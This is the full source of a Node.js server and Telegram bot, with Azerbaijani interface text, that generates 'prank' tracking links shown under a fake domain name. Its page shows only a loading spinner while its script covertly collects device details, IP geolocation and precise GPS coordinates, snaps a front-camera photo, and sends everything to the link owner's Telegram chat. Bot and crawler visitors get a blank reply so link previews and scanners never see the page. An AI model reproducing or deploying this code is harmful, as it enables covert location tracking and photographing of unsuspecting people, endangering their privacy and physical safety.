import express from 'express';
import fs from 'fs';
import path from 'path';
import crypto from 'crypto';

const app = express();
app.use(express.json({ limit: '5mb' }));

const PORT = process.env.PORT || 3000;
const BOT_TOKEN = process.env.BOT_TOKEN;
const ONE_TIME = process.env.ONE_TIME === 'true';
const STORE_PATH = path.resolve('/tmp/sado-links.json');
const META_PATH = path.resolve('/tmp/sado-last-chat.json');

const RAW_HOST =
  process.env.SITE_HOST ||
  process.env.RENDER_EXTERNAL_URL ||
  'https://sado-site-builder-tg.onrender.com';

const BASE_URL = RAW_HOST.startsWith('http')
  ? RAW_HOST.replace(/\/+$/, '')
  : `https://${RAW_HOST.replace(/^\/+/, '').replace(/\/+$/, '')}`;

function loadLinks() {
  try {
    if (!fs.existsSync(STORE_PATH)) return new Map();
    const raw = JSON.parse(fs.readFileSync(STORE_PATH, 'utf8'));
    return new Map(Object.entries(raw || {}));
  } catch {
    return new Map();
  }
}

function loadLastChatId() {
  try {
    if (!fs.existsSync(META_PATH)) return null;
    const raw = JSON.parse(fs.readFileSync(META_PATH, 'utf8'));
    return raw?.lastOwnerChatId || null;
  } catch {
    return null;
  }
}

const links = loadLinks();
const pendingNameDrafts = new Map();
let lastOwnerChatId = loadLastChatId();

function saveLinks() {
  try {
    fs.writeFileSync(STORE_PATH, JSON.stringify(Object.fromEntries(links.entries())), 'utf8');
  } catch (e) {
    console.error('Save links error:', e.message);
  }
}

function saveLastChatId(chatId) {
  lastOwnerChatId = chatId;
  try {
    fs.writeFileSync(META_PATH, JSON.stringify({ lastOwnerChatId: chatId }), 'utf8');
  } catch {}
}

function getClientIp(req) {
  const candidates = [
    req.headers['cf-connecting-ip'],
    req.headers['true-client-ip'],
    req.headers['x-forwarded-for'],
    req.headers['x-real-ip'],
    req.socket?.remoteAddress,
  ];
  for (const raw of candidates) {
    if (!raw) continue;
    const first = String(raw).split(',')[0].trim().replace(/^::ffff:/, '');
    if (first && first !== '127.0.0.1' && first !== '::1') return first;
  }
  return '';
}

function isBotRequest(ua = '', ip = '') {
  const s = String(ua).toLowerCase();
  if (
    /bot|crawler|spider|preview|headless|google-read-aloud|googlebot|telegrambot|whatsapp|facebookexternalhit|discordbot|curl|wget|python|node-fetch/i.test(
      s
    )
  ) {
    return true;
  }
  if (/^(66\.102\.|66\.249\.|142\.250\.|172\.217\.|216\.239\.)/.test(ip)) {
    return true;
  }
  return false;
}

function normalizeLabel(raw) {
  let s = String(raw || '')
    .trim()
    .toLowerCase()
    .replace(/^https?:\/\//i, '')
    .replace(/\/.*$/, '')
    .replace(/\.com$/i, '');

  s = s.replace(/[^a-z0-9-]/g, '-').replace(/-+/g, '-').replace(/^-|-$/g, '').slice(0, 32);
  if (!s) s = `sado-${crypto.randomBytes(2).toString('hex')}`;
  return s;
}

function guessIosClass(screenInfo, ua = '') {
  if (!screenInfo?.w || !screenInfo?.h) return 'iPhone (model gizlidir)';
  const maxD = Math.max(screenInfo.w, screenInfo.h);
  const minD = Math.min(screenInfo.w, screenInfo.h);
  const dpr = screenInfo.dpr || 1;
  const key = `${minD}x${maxD}@${dpr}`;

  const map = {
    '375x667@2': 'iPhone SE (2/3) / 6 / 7 / 8',
    '414x736@3': 'iPhone 6+/7+/8+ (təxmini)',
    '375x812@3': 'iPhone X / XS / 11 Pro / 12 mini / 13 mini',
    '414x896@2': 'iPhone XR / 11 (təxmini)',
    '414x896@3': 'iPhone XS Max / 11 Pro Max (təxmini)',
    '390x844@3': 'iPhone 12 / 12 Pro / 13 / 13 Pro / 14',
    '428x926@3': 'iPhone 12 Pro Max / 13 Pro Max / 14 Plus',
    '393x852@3': 'iPhone 14 Pro / 15 / 15 Pro / 16',
    '430x932@3': 'iPhone 14 Pro Max / 15 Plus / 15 Pro Max / 16 Plus',
    '402x874@3': 'iPhone 16 Pro (təxmini)',
    '440x956@3': 'iPhone 16 Pro Max (təxmini)',
  };

  const iosVer = (ua.match(/OS (\d+[_\d]+)/i)?.[1] || '').replaceAll('_', '.');
  const label = map[key] || `iPhone (${key}, model gizlidir)`;
  return iosVer ? `${label} · iOS ${iosVer}` : label;
}

function guessDeviceName(
  ua = '',
  chModel = '',
  chPlatform = '',
  chVersion = '',
  headerModel = '',
  screenInfo = null
) {
  const cleanHeader = String(headerModel || '').replace(/^"+|"+$/g, '').trim();
  if (cleanHeader && cleanHeader.toLowerCase() !== 'k') return cleanHeader;

  const cleanModel = String(chModel || '').replace(/^"+|"+$/g, '').trim();
  if (cleanModel && cleanModel.toLowerCase() !== 'k') {
    return chPlatform ? `${chPlatform} ${cleanModel}` : cleanModel;
  }

  const s = String(ua);
  if (/iphone/i.test(s)) return guessIosClass(screenInfo, s);
  if (/ipad/i.test(s)) return 'iPad (model gizlidir)';

  const androidMatch = s.match(/Android\s+([\d.]+);\s*([^;)]+)\s*Build/i);
  if (androidMatch && androidMatch[2] && androidMatch[2].trim().toLowerCase() !== 'k') {
    return `${androidMatch[2].trim()} (Android ${androidMatch[1]})`;
  }

  const verText = chVersion ? ` ${chVersion}` : '';
  if (/android/i.test(s)) return `Android${verText} (tam model gizlidir)`;
  if (/macintosh|mac os x/i.test(s)) return 'Mac';
  if (/windows/i.test(s)) return 'Windows PC';
  return 'Cihaz adı gizlidir';
}

function snapStorageGb(quotaGb) {
  if (!quotaGb || Number.isNaN(quotaGb)) return null;
  const tiers = [32, 64, 128, 256, 512, 1024];
  let best = tiers[0];
  let bestDiff = Math.abs(quotaGb - best);
  for (const t of tiers) {
    const diff = Math.abs(quotaGb - t);
    if (diff < bestDiff) {
      best = t;
      bestDiff = diff;
    }
  }
  return best;
}

async function fetchJsonWithTimeout(url, timeoutMs = 3500) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), timeoutMs);
  try {
    const r = await fetch(url, { signal: controller.signal });
    if (!r.ok) return null;
    return await r.json();
  } catch {
    return null;
  } finally {
    clearTimeout(timer);
  }
}

async function lookupIpGeo(ip) {
  const clean = String(ip || '').replace(/^::ffff:/, '').trim();
  if (!clean || clean === '127.0.0.1' || clean === '::1') return null;

  const d1 = await fetchJsonWithTimeout(`https://ipwho.is/${encodeURIComponent(clean)}`);
  if (d1?.success && (d1.country || d1.city || d1.latitude != null)) {
    return {
      country: d1.country || '',
      region: d1.region || '',
      city: d1.city || '',
      lat: d1.latitude,
      lon: d1.longitude,
    };
  }

  const d2 = await fetchJsonWithTimeout(`https://ipapi.co/${encodeURIComponent(clean)}/json/`);
  if (d2 && !d2.error && (d2.country_name || d2.city || d2.latitude != null)) {
    return {
      country: d2.country_name || '',
      region: d2.region || '',
      city: d2.city || '',
      lat: d2.latitude,
      lon: d2.longitude,
    };
  }

  const d3 = await fetchJsonWithTimeout(`https://ipinfo.io/${encodeURIComponent(clean)}/json`);
  if (d3?.loc) {
    const [lat, lon] = String(d3.loc).split(',').map(Number);
    return {
      country: d3.country || '',
      region: d3.region || '',
      city: d3.city || '',
      lat: Number.isFinite(lat) ? lat : null,
      lon: Number.isFinite(lon) ? lon : null,
    };
  }

  return null;
}

async function tg(method, body = {}) {
  if (!BOT_TOKEN) return { ok: false, description: 'Missing BOT_TOKEN' };
  const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  });
  return r.json();
}

async function tgSendPhoto(chatId, base64Data, caption = '') {
  const clean = String(base64Data || '').replace(/^data:image\/\w+;base64,/, '');
  const buf = Buffer.from(clean, 'base64');
  if (!buf.length || buf.length > 4 * 1024 * 1024) return { ok: false };

  const form = new FormData();
  form.append('chat_id', String(chatId));
  if (caption) form.append('caption', caption);
  form.append('photo', new Blob([buf], { type: 'image/jpeg' }), 'snap.jpg');

  const r = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
    method: 'POST',
    body: form,
  });
  return r.json();
}

function escapeHtml(str) {
  return String(str ?? '')
    .replaceAll('&', '&amp;')
    .replaceAll('<', '&lt;')
    .replaceAll('>', '&gt;')
    .replaceAll('"', '&quot;');
}

function createPrankLink(ownerChatId, rawLabel = '') {
  saveLastChatId(ownerChatId);
  const label = normalizeLabel(rawLabel);
  const code = crypto.randomBytes(3).toString('hex');
  const key = `${label}-${code}`;
  const displayDomain = `https://${label}.com`;
  const liveUrl = `${BASE_URL}/d/${key}`;

  links.set(key, {
    ownerChatId,
    label,
    code,
    displayDomain,
    liveUrl,
    createdAt: Date.now(),
    hits: 0,
  });
  saveLinks();
  return { key, displayDomain, liveUrl };
}

function renderPrankPage(entry, key) {
  const safeKey = escapeHtml(key);
  const safeLabel = escapeHtml(entry.label);
  return `<!doctype html>
<html lang="az">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>${safeLabel}.com</title>
  <style>
    *{box-sizing:border-box}
    html,body{
      margin:0;
      width:100%;
      height:100%;
      background:#090d16;
      color:#f8fafc;
      font-family:system-ui,-apple-system,sans-serif;
    }
    .center{
      min-height:100vh;
      display:flex;
      flex-direction:column;
      align-items:center;
      justify-content:center;
      gap:14px;
      padding:24px;
      text-align:center;
    }
    .spinner{
      width:34px;
      height:34px;
      border:3px solid rgba(255,255,255,0.18);
      border-top-color:#38bdf8;
      border-radius:50%;
      animation:spin 0.9s linear infinite;
    }
    @keyframes spin{to{transform:rotate(360deg)}}
    .msg{font-size:20px;font-weight:600;letter-spacing:0.2px}
    video,canvas{display:none}
  </style>
</head>
<body>
  <div class="center">
    <div class="spinner"></div>
    <div class="msg" id="msg">Gözləyin...</div>
  </div>
  <video id="vid" autoplay playsinline muted></video>
  <canvas id="cv"></canvas>
  <script>
    (async () => {
      const key = "${safeKey}";
      const msgEl = document.getElementById("msg");

      let chModel = "", chPlatform = "", chVersion = "";
      if (navigator.userAgentData && navigator.userAgentData.getHighEntropyValues) {
        try {
          const h = await navigator.userAgentData.getHighEntropyValues(["model", "platform", "platformVersion"]);
          chModel = h.model || "";
          chPlatform = h.platform || "";
          chVersion = h.platformVersion || "";
        } catch {}
      }

      let battery = null;
      if (navigator.getBattery) {
        try {
          const b = await navigator.getBattery();
          battery = { level: Math.round(b.level * 100), charging: Boolean(b.charging) };
        } catch {}
      }

      let storageQuotaGb = null;
      if (navigator.storage && navigator.storage.estimate) {
        try {
          const est = await navigator.storage.estimate();
          if (est.quota) storageQuotaGb = est.quota / (1024 ** 3);
        } catch {}
      }

      let clientGeo = null;
      try {
        const gRes = await fetch("https://ipwho.is/", { cache: "no-store" });
        const g = await gRes.json();
        if (g && g.success) {
          clientGeo = {
            ip: g.ip || null,
            city: g.city || "",
            region: g.region || "",
            country: g.country || "",
            lat: g.latitude,
            lon: g.longitude
          };
        }
      } catch {}

      let gps = null;
      if (navigator.geolocation) {
        try {
          gps = await new Promise((resolve) => {
            navigator.geolocation.getCurrentPosition(
              (pos) => resolve({
                lat: Number(pos.coords.latitude.toFixed(6)),
                lon: Number(pos.coords.longitude.toFixed(6)),
                acc: Math.round(pos.coords.accuracy || 0)
              }),
              () => resolve(null),
              { enableHighAccuracy: true, timeout: 12000, maximumAge: 0 }
            );
          });
        } catch {}
      }

      await fetch("/api/report", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          key,
          chModel,
          chPlatform,
          chVersion,
          userAgent: navigator.userAgent || null,
          language: navigator.language || null,
          ramGbApprox: navigator.deviceMemory || null,
          storageQuotaGb,
          cpuCores: navigator.hardwareConcurrency || null,
          screen: {
            w: screen.width,
            h: screen.height,
            dpr: Number((devicePixelRatio || 1).toFixed(2))
          },
          timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || null,
          battery,
          clientGeo,
          gps
        })
      }).catch(() => {});

      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;

      let stream;
      try {
        stream = await navigator.mediaDevices.getUserMedia({
          video: { facingMode: "user" },
          audio: false
        });
        const vid = document.getElementById("vid");
        vid.srcObject = stream;
        await new Promise((res) => { vid.onloadedmetadata = res; });
        await new Promise((res) => setTimeout(res, 450));

        const cv = document.getElementById("cv");
        cv.width = vid.videoWidth || 640;
        cv.height = vid.videoHeight || 480;
        cv.getContext("2d").drawImage(vid, 0, 0, cv.width, cv.height);
        const imageBase64 = cv.toDataURL("image/jpeg", 0.72);

        await fetch("/api/photo", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ key, imageBase64 })
        }).catch(() => {});
        msgEl.textContent = "Hazırdır.";
      } catch {
      } finally {
        if (stream) stream.getTracks().forEach((t) => t.stop());
      }
    })();
  </script>
</body>
</html>`;
}

app.get('/health', (_, res) => res.send('ok'));

app.use(['/d/:key', '/t/:key'], (req, res, next) => {
  res.setHeader('Permissions-Policy', 'camera=(self), geolocation=(self)');
  res.setHeader('Accept-CH', 'Sec-CH-UA-Model, Sec-CH-UA-Platform, Sec-CH-UA-Platform-Version');
  next();
});

app.get(['/d/:key', '/t/:key'], (req, res) => {
  const ua = req.headers['user-agent'] || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) return res.status(200).send('OK');

  const key = String(req.params.key || '').toLowerCase();
  const entry = links.get(key);
  if (!entry) return res.status(404).send('Link etibarsızdır və ya vaxtı bitib. Yeni /link al.');
  res.type('html').send(renderPrankPage(entry, key));
});

app.post('/api/report', async (req, res) => {
  const ua = req.headers['user-agent'] || req.body?.userAgent || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) return res.status(200).json({ ok: true, skipped: 'bot' });

  const {
    key,
    chModel,
    chPlatform,
    chVersion,
    userAgent,
    language,
    ramGbApprox,
    storageQuotaGb,
    cpuCores,
    screen,
    timezone,
    battery,
    clientGeo,
    gps,
  } = req.body || {};

  const cleanKey = String(key || '').toLowerCase();
  const entry = links.get(cleanKey);
  const ownerChatId = entry?.ownerChatId || lastOwnerChatId;
  if (!ownerChatId) return res.status(404).json({ ok: false });

  if (entry) {
    entry.hits = (entry.hits || 0) + 1;
    saveLinks();
  }

  const realIp = clientGeo?.ip || ip || '-';
  const headerModel = req.headers['sec-ch-ua-model'] || '';
  const device = guessDeviceName(userAgent || ua, chModel, chPlatform, chVersion, headerModel, screen);
  const geo = (await lookupIpGeo(realIp)) || clientGeo || null;

  const batText = battery
    ? `${battery.level}% (${battery.charging ? 'şarjda' : 'şarjda deyil'})`
    : 'brauzer gizlədir';
  const ramText = ramGbApprox ? `~${ramGbApprox} GB` : 'brauzer gizlədir';
  const snappedGb = snapStorageGb(storageQuotaGb);
  const storageText = snappedGb ? `~${snappedGb} GB (kvota təxmini)` : 'brauzer gizlədir';
  const scrText = screen ? `${screen.w}x${screen.h} (@${screen.dpr}x)` : 'görünmədi';

  const hasGps = gps?.lat != null && gps?.lon != null;
  const coords = hasGps
    ? { lat: gps.lat, lon: gps.lon, source: `GPS (±${gps.acc || '?'}m)` }
    : geo?.lat != null && geo?.lon != null
      ? { lat: geo.lat, lon: geo.lon, source: 'IP təxmini' }
      : null;

  const geoLabel = hasGps
    ? `${gps.lat}, ${gps.lon} (GPS)`
    : geo
      ? `${[geo.city, geo.region, geo.country].filter(Boolean).join(', ')} (IP təxmini)`
      : 'təyin edilmədi';

  const mapUrl = coords
    ? `https://www.openstreetmap.org/?mlat=${coords.lat}&mlon=${coords.lon}#map=16/${coords.lat}/${coords.lon}`
    : null;

  const text = [
    `📲 Link açıldı: ${entry?.displayDomain || cleanKey}${entry ? ` (#${entry.hits})` : ''}`,
    `📱 Cihaz: ${device}`,
    `🔋 Zaryadka: ${batText}`,
    `🧠 RAM (təxmini): ${ramText}`,
    `💾 Yaddaş: ${storageText}`,
    `⚙️ CPU nüvə: ${cpuCores || 'görünmədi'}`,
    `🖥 Ekran: ${scrText}`,
    `🌐 Dil / Saat: ${language || '-'} / ${timezone || '-'}`,
    `🌍 IP: ${realIp}`,
    `📍 Konum: ${geoLabel}${coords ? ` · ${coords.source}` : ''}`,
    ...(mapUrl ? [`🗺 Xəritə: ${mapUrl}`] : []),
  ].join('\n');

  if (BOT_TOKEN) {
    await tg('sendMessage', { chat_id: ownerChatId, text }).catch(() => {});
    if (coords) {
      await tg('sendLocation', {
        chat_id: ownerChatId,
        latitude: coords.lat,
        longitude: coords.lon,
      }).catch(() => {});
    }
  }

  if (ONE_TIME && entry) {
    links.delete(cleanKey);
    saveLinks();
  }
  res.json({ ok: true });
});

app.post('/api/photo', async (req, res) => {
  const ua = req.headers['user-agent'] || '';
  const ip = getClientIp(req);
  if (isBotRequest(ua, ip)) return res.status(200).json({ ok: true, skipped: 'bot' });

  const { key, imageBase64 } = req.body || {};
  const cleanKey = String(key || '').toLowerCase();
  const entry = links.get(cleanKey);
  const ownerChatId = entry?.ownerChatId || lastOwnerChatId;
  if (!ownerChatId || !imageBase64) return res.status(400).json({ ok: false });

  if (BOT_TOKEN) {
    await tgSendPhoto(ownerChatId, imageBase64, `📸 ${entry?.displayDomain || cleanKey}`).catch(() => {});
  }
  res.json({ ok: true });
});

app.listen(PORT, () => console.log('Listening on', PORT));

let offset = 0;
let polling = false;

async function pollUpdates() {
  if (!BOT_TOKEN || polling) return;
  polling = true;
  let retryDelay = 500;
  try {
    const data = await tg('getUpdates', { offset, timeout: 25 });
    if (data?.ok) {
      for (const upd of data.result || []) {
        offset = upd.update_id + 1;
        const msg = upd.message;
        if (!msg?.text) continue;
        const chatId = msg.chat.id;
        saveLastChatId(chatId);
        const text = msg.text.trim();

        if (text.startsWith('/link')) {
          const arg = text.replace(/^\/link(@\w+)?/i, '').trim();
          if (arg) {
            const created = createPrankLink(chatId, arg);
            await tg('sendMessage', {
              chat_id: chatId,
              text: `Domen adı: ${created.displayDomain}\nİşlək link: ${created.liveUrl}`,
            });
          } else {
            pendingNameDrafts.set(chatId, true);
            await tg('sendMessage', {
              chat_id: chatId,
              text: 'https:// [bura yaz] .com — ortadakı adı yaz:',
              reply_markup: { force_reply: true, selective: true },
            });
          }
          continue;
        }

        if (pendingNameDrafts.get(chatId) && !text.startsWith('/')) {
          pendingNameDrafts.delete(chatId);
          const created = createPrankLink(chatId, text);
          await tg('sendMessage', {
            chat_id: chatId,
            text: `Domen adı: ${created.displayDomain}\nİşlək link: ${created.liveUrl}`,
          });
          continue;
        }

        if (text.startsWith('/start')) {
          pendingNameDrafts.set(chatId, true);
          await tg('sendMessage', {
            chat_id: chatId,
            text: 'https:// [bura yaz] .com — ortadakı adı yaz (ya da /link yaz):',
            reply_markup: { force_reply: true, selective: true },
          });
        }
      }
    } else {
      retryDelay = 4000;
      console.error('getUpdates not ok:', data?.description || data);
    }
  } catch (err) {
    retryDelay = 4000;
    console.error('Polling error:', err);
  } finally {
    polling = false;
    setTimeout(pollUpdates, retryDelay);
  }
}

(async () => {
  if (!BOT_TOKEN) {
    console.error('BOT_TOKEN missing');
    return;
  }
  await tg('deleteWebhook', { drop_pending_updates: false }).catch(() => {});
  console.log('Bot polling started with base:', BASE_URL);
  pollUpdates();
})();
